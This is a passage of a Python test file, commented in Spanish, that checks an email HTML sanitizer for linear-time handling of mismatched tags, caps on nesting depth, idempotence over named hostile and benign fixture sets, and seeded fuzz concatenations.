# F. Rendimiento, anidamiento, idempotencia y fuzz
# -------------------------------------------------
def test_mismatched_end_tags_sanitize_in_linear_time():
    html = "<b>" * 200_000 + "</i>" * 200_000
    started = time.perf_counter()
    result = sanitize_email_html(html)
    elapsed = time.perf_counter() - started

    assert elapsed < 5.0, f"demasiado lento: {elapsed:.2f}s"
    assert result.html.count("<b>") <= eml_html_safe.MAX_NESTING_DEPTH


def test_nesting_depth_cap_preserves_text_and_closes_tags():
    depth = 300
    html = "<div>" * depth + "centro" + "</div>" * depth
    result = sanitize_email_html(html)

    assert "centro" in result.html
    open_divs = result.html.count("<div>")
    close_divs = result.html.count("</div>")
    assert open_divs <= eml_html_safe.MAX_NESTING_DEPTH
    assert open_divs == close_divs


@pytest.mark.parametrize("html", HOSTILE_HTML_FIXTURES + _EXTRA_HOSTILE_HREF + _EXTRA_HOSTILE_STYLE_ATTR
                         + _EXTRA_HOSTILE_STYLE_TAG + _EXTRA_HOSTILE_IMG_SRC + BENIGN_HTML_FIXTURES)
def test_sanitize_is_idempotent(html):
    _assert_sanitize_idempotent(html)


def test_sanitize_is_idempotent_with_resolved_cid():
    images = cids([(PNG_1X1, "image", "png", "<logo@example>")])
    html = '<p>x</p><img src="cid:logo@example" alt="logo">'
    _assert_sanitize_idempotent(html, images)


def test_sanitize_is_idempotent_on_valid_data_uri_image():
    uri = "data:image/png;base64," + base64.b64encode(PNG_1X1).decode()
    _assert_sanitize_idempotent(f'<img src="{uri}">')


def test_deterministic_fuzz_concatenations():
    rng = random.Random(1234)
    fragments = _fuzz_fragment_corpus()

    for _ in range(500):
        parts = [
            rng.choice(fragments)
            for _ in range(rng.randint(1, 8))
        ]
        html = "".join(parts)
        first = sanitize_email_html(html)
        second = sanitize_email_html(first.html)
        assert second.html == first.html
        assert second.blocked == {}
        _assert_sanitized_output_invariants(first.html)
